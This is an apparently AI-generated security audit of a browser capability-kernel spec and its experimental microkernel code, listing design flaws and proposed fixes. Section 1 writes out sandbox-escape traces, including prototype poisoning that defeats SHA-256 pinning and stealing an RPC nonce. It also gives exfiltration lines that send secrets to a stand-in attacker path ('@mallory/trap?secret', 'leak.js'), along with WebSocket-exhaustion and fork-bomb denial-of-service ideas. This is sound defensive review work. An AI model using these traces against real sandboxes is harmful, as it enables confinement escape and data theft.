# Cold Audit #1A — OS / POSIX / Capability Systems Architecture

*Raw unedited findings from cold isolated subagent (`OS Kernel Architect`) on `00-SUBSTRATE-PHYSICS.md`, `02-KERNEL-ABI-SPEC.md` (v1), and `experiments/exp01b_microkernel_v1.mjs`.*

---

## 1. Capability Isolation & Network Boundary

### [STRUCTURAL THEATER] Same-Realm `caps` Attenuation & "Unkillable" Chrome (`02` §1, §6; `exp01b:159–256`)
`Object.freeze(sys)` inside one V8 Realm provides **zero** confinement for `#!js`/`#!html`. `exp01b` Tests 4–5 only test cooperative politeness.

**Concrete exploit traces** by a child spawned via `sys.exec('js', code, { caps: { ask: false, room: false, read: false, dom: false, exec: false, worker: false } })`:
1. **Ambient authority bypass:** Child ignores `sys` completely and calls `new WebSocket('wss://<host>/@user/blog/live/slug')` (bypassing `caps.room`/`read`), `window.parent.postMessage(...)` or `window.addEventListener('message', ...)` to steal Studio's RPC nonce (bypassing `caps.ask`), `document.body.innerHTML = ''` to erase or spoof the "unkillable" Pause/Veil chrome (bypassing `caps.dom`), or `new Worker(URL.createObjectURL(...))` (bypassing `caps.worker` and watchdog).
2. **Kernel sabotage via shared intrinsics:** Child runs `String.prototype.startsWith = () => true` — silently defeating `actualSha.startsWith(ref.sha256Pin)` (`exp01b:121`). Or `Array.prototype.includes = () => false` — disabling cycle detection (`L105`). Or `while(true){}` — permanently freezing Pause/Veil (same for unmetered Ring-3 `01_engine.js`).
3. **`sys.read` policy bypass (`exp01b:204–215`):** `sys.read` never checks `fetched.immutable` or `ref.mutable`, never records `lineage`, and never increments `importCount`. Any ring with `caps.read` can load mutable unattributed code and `eval` it silently.

**Fix:** Separate hard isolation from in-realm calls. Move Layer-0's WebSocket, Studio RPC nonce, Pause/Kill (`SIGKILL`), and Veil `/proc` into an **outer kernel shell frame**. Execute untrusted cells and attenuated `sys.exec` children inside **nested `<iframe sandbox="allow-scripts" srcdoc="...">`** (isolated V8 Realm + DOM; `iframe.remove()` = true `SIGKILL`) or **`blob:` Workers** (`worker.terminate()`), communicating exclusively over `MessageChannel`. Never document same-realm `sys.exec` as capability attenuation.

### [LETHAL DESIGN FLAW] "Zero-Exfil" CSP Already Leaks to Every Attacker on `ces.pubcom.org` (`02` §7, §8.4; `00` §1.1, §1.4)
All users' Lua services (`/@<user>/<app>`) share ONE origin (`https://<host>` / `wss://<host>`). Section 7's `connect-src wss://<host>`, `script-src https://<host>`, and `font-src https://<host>` **already allow full exfiltration** via `new WebSocket('wss://<host>/@mallory/trap?secret')`, `<script src="https://<host>/@mallory/leak.js?...">`, or `@font-face` — before even discussing `img-src`. Worse, `'unsafe-inline'` lets injected `innerHTML` event handlers execute outside `sys`, and any untrusted cell can open 16 rogue WebSockets to exhaust `progws.js`'s `maxPerIp = 16` (`maxTotal = 64`).

**Fix:** Give nested guest `srcdoc` iframes `connect-src 'none'; font-src data:; img-src data: blob:;` (zero direct network egress). Outer shell holds ONE pinned WebSocket and delivers verified blog images/CAS assets as `blob:` URLs or bytes over `MessageChannel`.

---

## 2. `$PATH` Alias Resolution (`pathMap`)

### [LETHAL DESIGN FLAW] Mutable `$PATH` Destroys Immutability & Introduces Cross-Blog Dynamic Scoping (`02` §4; `exp01b:46–49`)
False Linux analogy: POSIX `execve` `#!` requires absolute paths and **never** searches `$PATH` (`#!/usr/bin/env` is a well-known reproducibility/security flaw).
- **Author-owned `own:meta.path`:** Updating `path["shimu"]` silently alters or backdoors every "immutable" historical `#!shimu` post without changing its SHA-256. `@mallory` can map `"shimu"` to a Trojan while source still displays `#!shimu`.
- **Reader-owned Studio prefs:** Two readers viewing the same immutable hash execute different interpreter versions; upgrades silently break archival posts.
- **Cross-blog dynamic scoping (`exp01b:46`):** One global `pathMap` resolves every ring. When `@bob` invokes `@alice/blog/tool#abc` whose Byte 0 is `#!shimu`, `@alice`'s pinned immutable tool runs under `@bob`'s/reader's `pathMap`.

**Fix:** **Evict `$PATH` from Layer 0.** Persisted/immutable cells MUST store cryptographically closed `#!cas:<sha256>` (or `#!@author/blog/slug#<sha256>`); Layer 0 rejects bare aliases on immutable cells. Move aliases to two honest layers: (1) write-time expansion in Studio upon save/freeze, and (2) read-time **Petname reverse-lookup** (`sha256 -> verified human label`) in Veil, which is unspoofable.

---

## 3. Unified `execve` Chain (`sys.stdin` + `sys.tail`)

### [LETHAL DESIGN FLAW] Broken Ring Identity, Dropped Args, `#!html` Contradiction, and Global State Bugs (`02` §3, §5; `exp01b`)
1. **Fake `sys.self`:** Only `I_0` (`#!js`) receives a `sys` frame. When Ring-4 `lunch-dsl` or Ring-3 `miniEditorCell` calls `sys.ask`, `askProxy` (`exp01b:174`) attributes `caller` to `I_0` (`shimuVmCell`), violating §6's claim that `sys.self` identifies the currently executing ring.
2. **Silent argument loss:** `bootSource` (`L248`) drops `rootEntry.args` whenever `chain.length > 1`; `shimuVmCell` (`L290`) drops `sys.args` whenever `tail.length > 0`. `parseShebang` (`L75`) splits only on ASCII `' '`, breaking tabs/quoting.
3. **Kernel-bricking global counters:** `importCount` (`L26, L103`) is kernel-global, never reset, and never deduplicated across sequential `sys.exec` calls: an essay with 33 `::calc` blocks or an editor doing 33 preview keystrokes permanently hits `max imports (32) exceeded`. `lineage` (`L27, L125`) is one shared array across unrelated `sys.exec` calls (corrupting royalty attribution). `sys.exec` (`L219, L235`) passes the stale pre-resolution `visited` array, breaking runtime recursive-exec cycle detection.
4. **`#!html` ABI breakage (`02` §3):** Inserting HTML into `sys.root.innerHTML` does not execute `<script>` tags; evaluating each `<script>` with `new AsyncFunction('sys', ...)` breaks multi-`<script>` top-level bindings and inline `onclick="..."` handlers (which run in global `window` scope without `sys`). Two `#!html` frames in one DOM collide on CSS, element IDs, and globals.
5. **Linear chains break DAGs, libraries, and live editors:** `#!` is strictly unary; libraries form DAGs (requiring an audited `sys.read`/`import` that enforces immutability and updates scoped `lineage`). An editor previewing `targetRaw` must duplicate kernel `#!` parsing to call `sys.exec(ref, body)` — and cannot preview plain prose (no `#!`) through `sys.exec`.

**Fix:** Preserve `{ body, args, ref, cell }` per ring in `tail`; scope `importCount` (with verified-CAS caching), `visited`, and `lineage` per process/invocation; expose `execRaw(bytes, opts)` for editors; boot `#!html` as an entire isolated `srcdoc` document with a `MessageChannel` bootstrap instead of `innerHTML` script rewriting.

---

## 4. Syscall Minimalism: Evictions vs. Missing Day-2 Primitives

### [STRUCTURAL THEATER] Blog/App Domain Logic Baked Into Layer 0 (`02` §6)
Section 1 forbids app opinions, yet Section 6 hardcodes a social blog into `ces-kernel/1`:
- **`sys.ask.{comment, keep, tip, save}`:** Hardcodes blog verbs; breaks any non-blog app (wiki, game, poll). **Fix:** Replace with one generic `sys.request(intent, payload)` RPC to the host broker.
- **`sys.telemetry` (`heat`, `views`, `comments`, `mentions`) & `sys.on('burn'|'comment'|...)`:** Blog schema in kernel ABI. **Fix:** Deliver over a generic host event/read port.
- **`sys.room.{send, set, state}`:** Hardcodes an unspecified KV/CRDT state-sync protocol (no conflict rules, key caps, or GC). **Fix:** Layer 0 provides one raw message channel; build state sync in userland.
- **`sys.list()`:** Assumes flat sibling blog cells. **Fix:** Fold into uniform `sys.read`/`sys.stat` namespace queries.
- **`sys.mode` (`"view"|"edit"`) & `royalty_bp` on `sys.self`:** Contradicts §5 ("no editor subsystem in Layer 0"). **Fix:** Delete `sys.mode`; pass capabilities + `args` + opaque `meta`.

### [MISSING PRIMITIVE] Binary Bytes (`Uint8Array`) End-to-End (`exp01b:113,199,218`)
`stdin`, `read`, `exec`, `parseShebang`, and `sha256` coerce everything to UTF-8 `String`, corrupting `.wasm`, PNG/audio assets, and CAS SHA-256 verification (contradicting §7's binary WS framing).
**Fix:** Use `Uint8Array` as the canonical byte type in `sys.read`, `sys.sha256`, `stdin`, and `exec`; parse `#!` on raw bytes up to `0x0A`.

### [MISSING PRIMITIVE] Lifecycle, Teardown (`SIGKILL`), and Resource Quotas
`sys.exec` returns only a Promise — no process handle (`kill()`), no `AbortSignal` (`sys.signal`), no `onUnmount`, no listener unsubscribe, and no cap on `spawnWorker` (trivial fork-bomb OOM). Live-preview re-renders leak RAF loops, WebAudio, WebGL contexts, listeners, and Workers forever.
**Fix:** Provide `sys.spawn(...) -> { kill(), exited, port }` and per-frame `sys.signal` (`AbortSignal`); tie all listeners, workers, and child iframes to frame teardown; enforce worker/time/memory quotas.

### [MISSING PRIMITIVE] Standard Output, Exit Status, and Visual Mount Slots
Layer 0 defines `stdin` with zero `stdout`, `stderr`, exit code, or child DOM slot. `bloggerish` (`exp01b:314`) hardcodes `r.value` (coupled to `shimuVmCell`'s ad-hoc JS return object), breaking cross-language composition, and multiple child widgets spawned via `sys.exec` have no isolated mount containers.
**Fix:** Standardize process completion/streaming (`{ code, stdout: Uint8Array, stderr: Uint8Array }` or `MessagePort` byte/message streams) and explicit isolated mount slots (nested `<iframe>` containers) for visual children.
